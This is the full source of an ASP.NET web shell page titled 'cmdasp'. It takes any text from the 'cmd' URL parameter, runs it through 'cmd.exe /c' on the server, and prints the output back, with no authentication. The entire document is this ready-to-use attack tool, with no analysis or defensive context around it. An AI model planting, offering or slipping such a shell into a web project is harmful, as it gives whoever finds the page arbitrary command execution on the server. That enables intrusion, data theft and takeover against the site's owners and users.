<%@ Page Language="C#" Debug="false" %>
<%@ Import Namespace="System.Diagnostics" %>
<%@ Import Namespace="System.IO" %>
<html>
<head><title>cmdasp</title></head>
<body>
<form method="get" action="">
  Cmd: <input type="text" name="cmd" style="width:700px" autofocus value="<%= Request.QueryString["cmd"] != null ? Server.HtmlEncode(Request.QueryString["cmd"]) : "" %>" />
  <input type="submit" value="Run" />
</form>
<pre style="background:#111;color:#eee;padding:10px;border:1px solid #555">
<%
string cmd = Request.QueryString["cmd"];
if (!string.IsNullOrEmpty(cmd)) {
    try {
        ProcessStartInfo psi = new ProcessStartInfo("cmd.exe", "/c " + cmd);
        psi.RedirectStandardOutput = true;
        psi.RedirectStandardError = true;
        psi.UseShellExecute = false;
        psi.CreateNoWindow = true;
        Process p = Process.Start(psi);
        string output = p.StandardOutput.ReadToEnd() + p.StandardError.ReadToEnd();
        p.WaitForExit();
        Response.Write(Server.HtmlEncode(output));
    } catch (Exception ex) {
        Response.Write("ERROR: " + Server.HtmlEncode(ex.Message));
    }
}
%>
</pre>
</body>
</html>
